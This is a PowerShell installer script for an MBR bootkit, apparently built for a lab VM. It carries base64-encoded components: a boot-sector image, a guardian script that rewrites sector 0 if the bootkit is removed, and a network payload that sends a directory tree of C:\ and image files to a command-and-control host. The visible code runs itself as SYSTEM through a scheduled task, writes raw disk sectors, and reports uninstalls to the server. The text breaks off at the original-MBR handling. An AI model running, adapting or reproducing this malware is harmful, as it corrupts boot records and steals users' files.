param(
    [switch]$Core,
    [switch]$Uninstall,
    [switch]$Stealth,
    [string]$ServerIP = '10.0.2.2',
    [int]$ServerPort = 4444,
    [int]$LogPort = 8082,
    [int]$FilePort = 8083
)
$ErrorActionPreference = 'Continue'

$BootkitB64  = '+jHAjtiO0LwAfPu+AHy4gACOwDH/uQAB86XqHwCAAPoxwI7QvAB8+7iAAI7YiBbQAL7DAC6KBEYIwHQJtA67BwDNEOvvuIAAjti+0QC0QooW0ADNE3ItHjHAjsAm/gYABSbGBgEFQibGBgIFSybGBgMFVB+4gACO2L7hALRDihbQAM0TuIAAjti+8QC0QooW0ADNE3IJihbQAOoAfAAAMcCOwLsAfLgBArkCALYAihbQAM0TcgmKFtAA6gB8AAD69Ov8Qk9PVEtJVCB2NQ0KAAAQAAEAAAUAAAIAAAAAAAAAEAABAAAFAAACAAAAAAAAABAAAQAAfAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABQT0xWRjEAAAAAAAAAAAAAAAAAAAAAAACIk323AACAICEAB/7//wAIAAAA8H8HAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAVao='
$GuardianB64 = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTdG9wJwpBZGQtVHlwZSAtVHlwZURlZmluaXRpb24gQCIKdXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnB1YmxpYyBzdGF0aWMgY2xhc3MgUmF3RGlza0cgewogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIiwgU2V0TGFzdEVycm9yPXRydWUsIENoYXJTZXQ9Q2hhclNldC5BdXRvKV0KICAgIHN0YXRpYyBleHRlcm4gSW50UHRyIENyZWF0ZUZpbGUoc3RyaW5nIG5hbWUsIHVpbnQgYWNjZXNzLCB1aW50IHNoYXJlLCBJbnRQdHIgc2VjLCB1aW50IGRpc3AsIHVpbnQgZmxhZ3MsIEludFB0ciB0ZW1wbCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3I9dHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgUmVhZEZpbGUoSW50UHRyIGgsIGJ5dGVbXSBidWYsIHVpbnQgbiwgb3V0IHVpbnQgcmVhZCwgSW50UHRyIG92KTsKICAgIFtEbGxJbXBvcnQoImtlcm5lbDMyLmRsbCIsIFNldExhc3RFcnJvcj10cnVlKV0KICAgIHN0YXRpYyBleHRlcm4gYm9vbCBXcml0ZUZpbGUoSW50UHRyIGgsIGJ5dGVbXSBidWYsIHVpbnQgbiwgb3V0IHVpbnQgd3JpdHRlbiwgSW50UHRyIG92KTsKICAgIFtEbGxJbXBvcnQoImtlcm5lbDMyLmRsbCIsIFNldExhc3RFcnJvcj10cnVlKV0KICAgIHN0YXRpYyBleHRlcm4gYm9vbCBTZXRGaWxlUG9pbnRlckV4KEludFB0ciBoLCBsb25nIGRpc3QsIG91dCBsb25nIG5wLCB1aW50IG1ldGhvZCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3I9dHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgRmx1c2hGaWxlQnVmZmVycyhJbnRQdHIgaCk7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3I9dHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgQ2xvc2VIYW5kbGUoSW50UHRyIGgpOwogICAgY29uc3QgdWludCBHRU5FUklDX1JFQUQ9MHg4MDAwMDAwMCwgR0VORVJJQ19XUklURT0weDQwMDAwMDAwOwogICAgY29uc3QgdWludCBGSUxFX1NIQVJFX1JFQUQ9MSwgRklMRV9TSEFSRV9XUklURT0yLCBPUEVOX0VYSVNUSU5HPTMsIEZJTEVfQkVHSU49MCwgRklMRV9GTEFHX1dSSVRFX1RIUk9VR0g9MHg4MDAwMDAwMDsKICAgIHN0YXRpYyBJbnRQdHIgT3BlbihzdHJpbmcgcGF0aCwgdWludCBhY2Nlc3MsIGxvbmcgb2Zmc2V0KSB7CiAgICAgICAgSW50UHRyIGggPSBDcmVhdGVGaWxlKHBhdGgsIGFjY2VzcywgRklMRV9TSEFSRV9SRUFEfEZJTEVfU0hBUkVfV1JJVEUsIEludFB0ci5aZXJvLCBPUEVOX0VYSVNUSU5HLCBGSUxFX0ZMQUdfV1JJVEVfVEhST1VHSCwgSW50UHRyLlplcm8pOwogICAgICAgIGlmIChoID09IChJbnRQdHIpKC0xKSkgdGhyb3cgbmV3IFN5c3RlbS5Db21wb25lbnRNb2RlbC5XaW4zMkV4Y2VwdGlvbihNYXJzaGFsLkdldExhc3RXaW4zMkVycm9yKCkpOwogICAgICAgIGxvbmcgbnA7CiAgICAgICAgaWYoIVNldEZpbGVQb2ludGVyRXgoaCwgb2Zmc2V0LCBvdXQgbnAsIEZJTEVfQkVHSU4pKSB7IENsb3NlSGFuZGxlKGgpOyB0aHJvdyBuZXcgU3lzdGVtLkNvbXBvbmVudE1vZGVsLldpbjMyRXhjZXB0aW9uKE1hcnNoYWwuR2V0TGFzdFdpbjMyRXJyb3IoKSk7IH0KICAgICAgICByZXR1cm4gaDsKICAgIH0KICAgIHB1YmxpYyBzdGF0aWMgYnl0ZVtdIFJlYWRTZWN0b3JzKHN0cmluZyBwYXRoLCBsb25nIGxiYSwgaW50IGNvdW50KSB7CiAgICAgICAgYnl0ZVtdIGJ1ZiA9IG5ldyBieXRlWzUxMkwqY291bnRdOwogICAgICAgIEludFB0ciBoID0gT3BlbihwYXRoLCBHRU5FUklDX1JFQUQsIGxiYSo1MTIpOwogICAgICAgIHRyeSB7IHVpbnQgcmQ7IGlmKCFSZWFkRmlsZShoLCBidWYsICh1aW50KWJ1Zi5MZW5ndGgsIG91dCByZCwgSW50UHRyLlplcm8pKSB0aHJvdyBuZXcgU3lzdGVtLkNvbXBvbmVudE1vZGVsLldpbjMyRXhjZXB0aW9uKE1hcnNoYWwuR2V0TGFzdFdpbjMyRXJyb3IoKSk7IH0KICAgICAgICBmaW5hbGx5IHsgQ2xvc2VIYW5kbGUoaCk7IH0KICAgICAgICByZXR1cm4gYnVmOwogICAgfQogICAgcHVibGljIHN0YXRpYyB2b2lkIFdyaXRlU2VjdG9ycyhzdHJpbmcgcGF0aCwgbG9uZyBsYmEsIGJ5dGVbXSBkYXRhKSB7CiAgICAgICAgSW50UHRyIGggPSBPcGVuKHBhdGgsIEdFTkVSSUNfUkVBRHxHRU5FUklDX1dSSVRFLCBsYmEqNTEyKTsKICAgICAgICB0cnkgeyB1aW50IHdyOyBpZighV3JpdGVGaWxlKGgsIGRhdGEsICh1aW50KWRhdGEuTGVuZ3RoLCBvdXQgd3IsIEludFB0ci5aZXJvKSkgdGhyb3cgbmV3IFN5c3RlbS5Db21wb25lbnRNb2RlbC5XaW4zMkV4Y2VwdGlvbihNYXJzaGFsLkdldExhc3RXaW4zMkVycm9yKCkpOyBGbHVzaEZpbGVCdWZmZXJzKGgpOyB9CiAgICAgICAgZmluYWxseSB7IENsb3NlSGFuZGxlKGgpOyB9CiAgICB9Cn0KIkAKCiRsb2cgPSAnQzpcUHJvZ3JhbURhdGFcbWJyZ3VhcmQubG9nJwpmdW5jdGlvbiBMKCRtKSB7ICIkKEdldC1EYXRlIC1Gb3JtYXQgcykgJG0iIHwgT3V0LUZpbGUgLUFwcGVuZCAtRW5jb2RpbmcgYXNjaWkgJGxvZyB9Cgoka2l0Q2FuZGlkYXRlcyAgPSBAKCdDOlxoaXZlc1xib290a2l0LmJpbicsICdDOlxXaW5kb3dzXFN5c3RlbTMyXGRyaXZlcnNcZXRjXGJvb3RraXQuYmluJywgJ0M6XFByb2dyYW1EYXRhXGJvb3RraXQuYmluJykKJG9yaWdDYW5kaWRhdGVzID0gQCgnQzpcaGl2ZXNcbWJyX29yaWcuYmluJywgJ0M6XFdpbmRvd3NcU3lzdGVtMzJcZHJpdmVyc1xldGNcbWJyX29yaWcuYmluJywgJ0M6XFByb2dyYW1EYXRhXG1icl9vcmlnLmJpbicpCiRraXRQYXRoICA9ICRraXRDYW5kaWRhdGVzICB8IFdoZXJlLU9iamVjdCB7IFRlc3QtUGF0aCAkXyB9IHwgU2VsZWN0LU9iamVjdCAtRmlyc3QgMQokb3JpZ1BhdGggPSAkb3JpZ0NhbmRpZGF0ZXMgfCBXaGVyZS1PYmplY3QgeyBUZXN0LVBhdGggJF8gfSB8IFNlbGVjdC1PYmplY3QgLUZpcnN0IDEKaWYgKC1ub3QgJGtpdFBhdGggLW9yIC1ub3QgJG9yaWdQYXRoKSB7IEwgIkVSUk9SOiBtaXNzaW5nIGtpdC9vcmlnIGJhY2t1cCI7IGV4aXQgMSB9Cgoka2l0ICA9IFtTeXN0ZW0uSU8uRmlsZV06OlJlYWRBbGxCeXRlcygka2l0UGF0aCkKJG9yaWcgPSBbU3lzdGVtLklPLkZpbGVdOjpSZWFkQWxsQnl0ZXMoJG9yaWdQYXRoKQokZGlzayA9ICdcXC5cUGh5c2ljYWxEcml2ZTAnCgp0cnkgewogICAgJGN1ciA9IFtSYXdEaXNrR106OlJlYWRTZWN0b3JzKCRkaXNrLCAwLCAxKQogICAgaWYgKFtDb252ZXJ0XTo6VG9CYXNlNjRTdHJpbmcoJGN1cikgLWVxIFtDb252ZXJ0XTo6VG9CYXNlNjRTdHJpbmcoJGtpdCkpIHsKICAgICAgICBMICJPSzogTEJBMCA9IGJvb3RraXQgKG5vIGFjdGlvbikiCiAgICAgICAgZXhpdCAwCiAgICB9CiAgICBMICJDSEFOR0UgREVURUNURUQ6IExCQTAgIT0gYm9vdGtpdCAtPiByZXN0b3JpbmciCiAgICBbUmF3RGlza0ddOjpXcml0ZVNlY3RvcnMoJGRpc2ssIDEsICRvcmlnKQogICAgW1Jhd0Rpc2tHXTo6V3JpdGVTZWN0b3JzKCRkaXNrLCAwLCAka2l0KQogICAgJGNoayA9IFtSYXdEaXNrR106OlJlYWRTZWN0b3JzKCRkaXNrLCAwLCAxKQogICAgaWYgKFtDb252ZXJ0XTo6VG9CYXNlNjRTdHJpbmcoJGNoaykgLWVxIFtDb252ZXJ0XTo6VG9CYXNlNjRTdHJpbmcoJGtpdCkpIHsgTCAiUkVTVE9SRUQgYm9vdGtpdCB0byBMQkEwIiB9CiAgICBlbHNlIHsgTCAiRVJST1I6IHJlc3RvcmUgdmVyaWZpY2F0aW9uIGZhaWxlZCIgfQp9IGNhdGNoIHsKICAgIEwgIkVSUk9SOiAkXyIKfQo='
$NetB64      = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdDb250aW51ZScKCiRzZXJ2ZXIgPSAnMTAuMC4yLjInCiRwb3J0ICAgPSA0NDQ0CiRmaWxlUG9ydCA9IDgwODMKJGNmZyA9ICdDOlxoaXZlc1xjMi5jb25mJwppZiAoVGVzdC1QYXRoICRjZmcpIHsKICAgIGZvcmVhY2ggKCRsaW5lIGluIEdldC1Db250ZW50ICRjZmcpIHsKICAgICAgICBpZiAoJGxpbmUgLW1hdGNoICdeXHMqc2VydmVyXHMqPVxzKiguKz8pXHMqJCcpIHsgJHNlcnZlciA9ICRNYXRjaGVzWzFdIH0KICAgICAgICBpZiAoJGxpbmUgLW1hdGNoICdeXHMqcG9ydFxzKj1ccyooXGQrKScpICAgICAgIHsgJHBvcnQgICA9IFtpbnRdJE1hdGNoZXNbMV0gfQogICAgICAgIGlmICgkbGluZSAtbWF0Y2ggJ15ccypmaWxlcG9ydFxzKj1ccyooXGQrKScpICAgeyAkZmlsZVBvcnQgPSBbaW50XSRNYXRjaGVzWzFdIH0KICAgIH0KfQoKJGRlc2sgPSAnQzpcVXNlcnNcdmFncmFudFxEZXNrdG9wJwppZiAoLW5vdCAoVGVzdC1QYXRoICRkZXNrKSkgeyAkZGVzayA9ICIkZW52OlBVQkxJQ1xEZXNrdG9wIiB9CiRsb2cgPSBKb2luLVBhdGggJGRlc2sgJ2Jvb3RraXRfbmV0d29ya19sb2cudHh0JwpmdW5jdGlvbiBMKCRtKSB7ICIkKEdldC1EYXRlIC1Gb3JtYXQgJ3l5eXktTU0tZGQgSEg6bW06c3MnKSAkbSIgfCBPdXQtRmlsZSAtQXBwZW5kIC1FbmNvZGluZyB1dGY4ICRsb2cgfQoKTCAiPT09IGJvb3RraXQgbmV0d29yayBwYXlsb2FkIFNUQVJUICh1c2VyPSRlbnY6VVNFUk5BTUUgaG9zdD0kZW52OkNPTVBVVEVSTkFNRSBzZXJ2ZXI9JHtzZXJ2ZXJ9OiRwb3J0KSA9PT0iCgokYzEgPSBOZXctT2JqZWN0IFN5c3RlbS5OZXQuU29ja2V0cy5UY3BDbGllbnQKdHJ5IHsKICAgICRpYXIgPSAkYzEuQmVnaW5Db25uZWN0KCc4LjguOC44JywgNTMsICRudWxsLCAkbnVsbCkKICAgIGlmICgkaWFyLkFzeW5jV2FpdEhhbmRsZS5XYWl0T25lKDUwMDApKSB7ICRjMS5FbmRDb25uZWN0KCRpYXIpOyBMICJORVQgOC44LjguODo1MyBDT05ORUNUIE9LIjsgJGMxLkNsb3NlKCkgfQogICAgZWxzZSB7IEwgIk5FVCA4LjguOC44OjUzIENPTk5FQ1QgVElNRU9VVCIgfQp9IGNhdGNoIHsgTCAoIk5FVCA4LjguOC44OjUzIENPTk5FQ1QgRkFJTDogIiArICRfLkV4Y2VwdGlvbi5NZXNzYWdlKSB9CgojIC0tLS0gMSkgc2VuZCB0cmVlIG9mIEM6XCAtLS0tCiRjbGllbnQgPSAkbnVsbAokY29ubmVjdGVkID0gJGZhbHNlCnRyeSB7CiAgICAkY2xpZW50ID0gTmV3LU9iamVjdCBTeXN0ZW0uTmV0LlNvY2tldHMuVGNwQ2xpZW50CiAgICAkaWFyID0gJGNsaWVudC5CZWdpbkNvbm5lY3QoJHNlcnZlciwgJHBvcnQsICRudWxsLCAkbnVsbCkKICAgIGlmICgkaWFyLkFzeW5jV2FpdEhhbmRsZS5XYWl0T25lKDYwMDApKSB7CiAgICAgICAgJGNsaWVudC5FbmRDb25uZWN0KCRpYXIpCiAgICAgICAgJGNvbm5lY3RlZCA9ICR0cnVlCiAgICAgICAgTCAiQzIgJHtzZXJ2ZXJ9OiRwb3J0IENPTk5FQ1QgT0siCiAgICB9IGVsc2UgewogICAgICAgIEwgIkMyICR7c2VydmVyfTokcG9ydCBDT05ORUNUIFRJTUVPVVQiCiAgICB9Cn0gY2F0Y2ggeyBMICgiQzIgQ09OTkVDVCBGQUlMOiAiICsgJF8uRXhjZXB0aW9uLk1lc3NhZ2UpIH0KCmlmICgkY29ubmVjdGVkIC1hbmQgJGNsaWVudCkgewogICAgdHJ5IHsKICAgICAgICAkdG1wID0gSm9pbi1QYXRoICRlbnY6VEVNUCAnYmtfdHJlZS50eHQnCiAgICAgICAgTCAiR2VuZXJhdGluZyB0cmVlIG9mIEM6XCAuLi4iCiAgICAgICAgJiBjbWQuZXhlIC9jICJ0cmVlIEM6XCAvRiAvQSIgMj4mMSB8IE91dC1GaWxlIC1FbmNvZGluZyBhc2NpaSAkdG1wCiAgICAgICAgaWYgKFRlc3QtUGF0aCAkdG1wKSB7CiAgICAgICAgICAgICRkYXRhID0gW1N5c3RlbS5JTy5GaWxlXTo6UmVhZEFsbEJ5dGVzKCR0bXApCiAgICAgICAgICAgIEwgIlRSRUUgZ2VuZXJhdGVkOiAkKCRkYXRhLkxlbmd0aCkgYnl0ZXMiCiAgICAgICAgICAgICRzID0gJGNsaWVudC5HZXRTdHJlYW0oKQogICAgICAgICAgICAkcy5Xcml0ZSgkZGF0YSwgMCwgJGRhdGEuTGVuZ3RoKQogICAgICAgICAgICAkcy5GbHVzaCgpCiAgICAgICAgICAgIEwgIlNFTlQgJCgkZGF0YS5MZW5ndGgpIGJ5dGVzIHRvIEMyICR7c2VydmVyfTokcG9ydCIKICAgICAgICB9IGVsc2UgeyBMICJUUkVFIGdlbmVyYXRpb24gRkFJTEVEIChubyBmaWxlKSIgfQogICAgfSBjYXRjaCB7IEwgKCJTRU5EIEZBSUw6ICIgKyAkXy5FeGNlcHRpb24uTWVzc2FnZSkgfQogICAgZmluYWxseSB7IHRyeSB7ICRjbGllbnQuQ2xvc2UoKSB9IGNhdGNoIHt9IH0KfQoKIyAtLS0tIDIpIGV4ZmlsdHJhdGUgZmlyc3QgNSBwbmcvanBnIGltYWdlcyAtLS0tCnRyeSB7CiAgICAkaW1ncyA9IEdldC1DaGlsZEl0ZW0gLVBhdGggJ0M6XConIC1SZWN1cnNlIC1Gb3JjZSAtSW5jbHVkZSAnKi5wbmcnLCcqLmpwZycsJyouanBlZycgLUVycm9yQWN0aW9uIFNpbGVudGx5Q29udGludWUgfAogICAgICAgICAgICBXaGVyZS1PYmplY3QgeyAtbm90ICRfLlBTSXNDb250YWluZXIgfSB8IFNlbGVjdC1PYmplY3QgLUZpcnN0IDUKICAgIEwgIklNQUdFUyBmb3VuZDogJCgkaW1ncy5Db3VudCkiCiAgICBmb3JlYWNoICgkaW1nIGluICRpbWdzKSB7CiAgICAgICAgdHJ5IHsKICAgICAgICAgICAgJGJ5dGVzID0gW1N5c3RlbS5JTy5GaWxlXTo6UmVhZEFsbEJ5dGVzKCRpbWcuRnVsbE5hbWUpCiAgICAgICAgICAgICRmYyA9IE5ldy1PYmplY3QgU3lzdGVtLk5ldC5Tb2NrZXRzLlRjcENsaWVudAogICAgICAgICAgICAkaWFyID0gJGZjLkJlZ2luQ29ubmVjdCgkc2VydmVyLCAkZmlsZVBvcnQsICRudWxsLCAkbnVsbCkKICAgICAgICAgICAgaWYgKC1ub3QgJGlhci5Bc3luY1dhaXRIYW5kbGUuV2FpdE9uZSg1MDAwKSkgeyAkZmMuQ2xvc2UoKTsgTCAiSU1HIGNvbm5lY3QgVElNRU9VVCAkKCRpbWcuRnVsbE5hbWUpIjsgY29udGludWUgfQogICAgICAgICAgICAkZmMuRW5kQ29ubmVjdCgkaWFyKQogICAgICAgICAgICAkZnMgPSAkZmMuR2V0U3RyZWFtKCkKICAgICAgICAgICAgJGhkciA9ICJGSUxFfCQoJGltZy5OYW1lKXwkKCRieXRlcy5MZW5ndGgpYG4iCiAgICAgICAgICAgICRoYiA9IFtTeXN0ZW0uVGV4dC5FbmNvZGluZ106OlVURjguR2V0Qnl0ZXMoJGhkcikKICAgICAgICAgICAgJGZzLldyaXRlKCRoYiwgMCwgJGhiLkxlbmd0aCkKICAgICAgICAgICAgJGZzLldyaXRlKCRieXRlcywgMCwgJGJ5dGVzLkxlbmd0aCkKICAgICAgICAgICAgJGZzLkZsdXNoKCkKICAgICAgICAgICAgJGZjLkNsb3NlKCkKICAgICAgICAgICAgTCAiSU1HIFNFTlQgJCgkaW1nLkZ1bGxOYW1lKSAoJCgkYnl0ZXMuTGVuZ3RoKSBCKSB0byAke3NlcnZlcn06JGZpbGVQb3J0IgogICAgICAgIH0gY2F0Y2ggeyBMICgiSU1HIFNFTkQgRkFJTCAkKCRpbWcuRnVsbE5hbWUpOiAiICsgJF8uRXhjZXB0aW9uLk1lc3NhZ2UpIH0KICAgIH0KfSBjYXRjaCB7IEwgKCJJTUFHRSBTRUFSQ0ggRkFJTDogIiArICRfLkV4Y2VwdGlvbi5NZXNzYWdlKSB9CgpMICI9PT0gYm9vdGtpdCBuZXR3b3JrIHBheWxvYWQgRU5EID09PSIK'
$PayloadB64  = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTaWxlbnRseUNvbnRpbnVlJwokbXNnID0gInB3bmVkIGJ5IHRoZSBCSU9TIGJvb3RraXQiCiRzdGFtcCA9IChHZXQtRGF0ZSkuVG9TdHJpbmcoJ3l5eXktTU0tZGQgSEg6bW06c3MnKQokYm9keSA9ICIkbXNnYHJgblRpbWUgOiAkc3RhbXBgcmBuSG9zdCA6ICRlbnY6Q09NUFVURVJOQU1FYHJgblVzZXIgOiAkZW52OlVTRVJOQU1FYHJgbiIKJHRhcmdldHMgPSBAKCdDOlxVc2Vyc1x2YWdyYW50XERlc2t0b3AnKSB8IFdoZXJlLU9iamVjdCB7IFRlc3QtUGF0aCAkXyB9CmlmICgtbm90ICR0YXJnZXRzKSB7ICR0YXJnZXRzID0gQCgiJGVudjpQVUJMSUNcRGVza3RvcCIpIH0KZm9yZWFjaCAoJGQgaW4gJHRhcmdldHMpIHsKICAgICRmID0gSm9pbi1QYXRoICRkICdwd25lZF9ieV9ib290a2l0LnR4dCcKICAgIHRyeSB7CiAgICAgICAgW1N5c3RlbS5JTy5GaWxlXTo6V3JpdGVBbGxUZXh0KCRmLCAkYm9keSkKICAgICAgICAiV1JPVEUgJGYiIHwgT3V0LUZpbGUgLUFwcGVuZCAtRW5jb2RpbmcgYXNjaWkgJ0M6XGhpdmVzXHBheWxvYWRfbG9nLnR4dCcKICAgIH0gY2F0Y2ggewogICAgICAgICJGQUlMICRmIDogJF8iIHwgT3V0LUZpbGUgLUFwcGVuZCAtRW5jb2RpbmcgYXNjaWkgJ0M6XGhpdmVzXHBheWxvYWRfbG9nLnR4dCcKICAgIH0KfQo='

function DecodeTo([string]$b64, [string]$path) {
    [System.IO.File]::WriteAllBytes($path, [Convert]::FromBase64String($b64))
}
function Get-StubSig($b) {
    return ($b[0] -eq 0xFA -and $b[1] -eq 0x31 -and $b[2] -eq 0xC0 -and $b[3] -eq 0x8E -and $b[4] -eq 0xD8 -and $b[5] -eq 0x8E)
}
function Get-Magic($b) {
    $m = [System.Text.Encoding]::ASCII.GetBytes('POLVF1')
    for ($i = 0; $i -lt $m.Length; $i++) { if ($b[416 + $i] -ne $m[$i]) { return $false } }
    return $true
}
function Is-OriginalMbr($b) {
    return (($b[510] -eq 0x55) -and ($b[511] -eq 0xAA) -and (-not (Get-StubSig $b)))
}

if (-not $Core) {
    $me = $MyInvocation.MyCommand.Path
    $extra = ''
    if ($Uninstall) { $extra = ' -Uninstall' }
    if ($Stealth) { $extra = $extra + ' -Stealth' }
    $tr = "powershell -NoProfile -ExecutionPolicy Bypass -File `"$me`" -Core$extra -ServerIP $ServerIP -ServerPort $ServerPort -LogPort $LogPort -FilePort $FilePort"
    schtasks /create /tn PolVF_install /tr "$tr" /sc once /st 00:00 /ru SYSTEM /f | Out-Null
    schtasks /run /tn PolVF_install | Out-Null
    Start-Sleep -Seconds 12
    schtasks /delete /tn PolVF_install /f | Out-Null
    if (Test-Path 'C:\ProgramData\polish_virus_install.log') { Get-Content 'C:\ProgramData\polish_virus_install.log' }
    else { 'installer core log not found' }
    exit
}

$log = 'C:\ProgramData\polish_virus_install.log'
"=== core start $(Get-Date -Format s) user=$env:USERNAME server=${ServerIP}:$ServerPort log=${LogPort} file=${FilePort} ===" | Out-File -Append -Encoding utf8 $log
function L($m) { "$(Get-Date -Format s) $m" | Out-File -Append -Encoding utf8 $log }

New-Item -ItemType Directory -Force -Path 'C:\hives' | Out-Null
DecodeTo $GuardianB64 'C:\hives\mbr_guardian.ps1'
DecodeTo $NetB64      'C:\hives\net_payload.ps1'
DecodeTo $PayloadB64  'C:\hives\payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\run_payload.bat'    -Value 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\run_netpayload.bat' -Value 'powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\net_payload.ps1'
Set-Content -Encoding ascii -Path 'C:\hives\c2.conf'            -Value ("server={0}`r`nport={1}`r`nlogport={2}`r`nfileport={3}" -f $ServerIP, $ServerPort, $LogPort, $FilePort)
L "components decoded; c2.conf -> ${ServerIP}:$ServerPort (log $LogPort)"

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDiskPV {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2, OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try { uint wr; if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); FlushFileBuffers(h); }
        finally { CloseHandle(h); }
    }
}
"@

$disk = '\\.\PhysicalDrive0'

if ($Uninstall) {
    L '=== UNINSTALL requested ==='
    $names = @('mbr_guardian_boot','mbr_guardian_periodic','bootkit_payload','bootkit_net','bkdeploy','bknet','bkregdump','bkcmp')
    foreach ($n in $names) { & schtasks /delete /tn $n /f 2>$null | Out-Null }
    try {
        $csv = & schtasks /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            $first = ($line -split '","')[0].Trim('"')
            if ($first -match '^(bootkit_|mbr_guardian_)') { & schtasks /delete /tn $first /f 2>$null | Out-Null; L "deleted task $first" }
        }
    } catch {}
    L 'scheduled tasks removed (registry/TaskCache persistence cleared)'

    $orig = $null
    if (Test-Path 'C:\hives\mbr_orig.bin') { $t = [System.IO.File]::ReadAllBytes('C:\hives\mbr_orig.bin'); if (Is-OriginalMbr $t) { $orig = $t } }
    if (-not $orig) { $t = [RawDiskPV]::ReadSectors($disk, 1, 1); if (Is-OriginalMbr $t) { $orig = $t } }
    if ($orig) {
        [RawDiskPV]::WriteSectors($disk, 0, $orig)
        $chk = [RawDiskPV]::ReadSectors($disk, 0, 1)
        $ok = ($chk.Length -eq $orig.Length)
        if ($ok) { for ($i = 0; $i -lt 512; $i++) { if ($chk[$i] -ne $orig[$i]) { $ok = $false; break } } }
        if ($ok) { L 'MBR restored to ORIGINAL (bootkit removed from boot sector)' } else { L 'ERROR: MBR restore verification FAILED' }
    } else {
        L 'WARNING: original MBR unknown -> MBR left as-is (bootkit still active)'
    }

    Remove-Item 'C:\hives\bootkit.bin','C:\hives\mbr_orig.bin','C:\hives\mbr_guardian.ps1','C:\hives\net_payload.ps1','C:\hives\payload.ps1','C:\hives\run_payload.bat','C:\hives\run_netpayload.bat','C:\hives\c2.conf','C:\Windows\System32\drivers\etc\bootkit.bin','C:\Windows\System32\drivers\etc\mbr_orig.bin','C:\Windows\System32\drivers\etc\mbr_guardian.ps1','C:\ProgramData\bootkit.bin' -Force -ErrorAction SilentlyContinue
    L 'bootkit files removed (best effort)'

    $mid = ''
    try { $mid = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -ErrorAction Stop).MachineGuid } catch {}
    if (-not $mid) { $mid = $env:COMPUTERNAME }
    $ts = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
    $rec = "UNINSTALL|$mid|$ts|uninstalled|$env:COMPUTERNAME"
    L "record: $rec"
    try {
        $c = New-Object System.Net.Sockets.TcpClient
        $iar = $c.BeginConnect($ServerIP, $LogPort, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne(5000)) {
            $c.EndConnect($iar); $s = $c.GetStream()
            $b = [System.Text.Encoding]::ASCII.GetBytes($rec + "`n")
            $s.Write($b, 0, $b.Length); $s.Flush(); $c.Close()
            L "uninstall record SENT to ${ServerIP}:$LogPort"
        } else { $c.Close() }
    } catch {}
    L '=== UNINSTALL end ==='
    exit
}

$tpl  = [Convert]::FromBase64String($BootkitB64)
$cur  = [RawDiskPV]::ReadSectors($disk, 0, 1)
$isOurs   = ((Get-StubSig $cur) -or (Get-Magic $cur))
$hasMagic = (Get-Magic $cur)

# --- determine original MBR (for chainload) ---
if (-not $isOurs) {
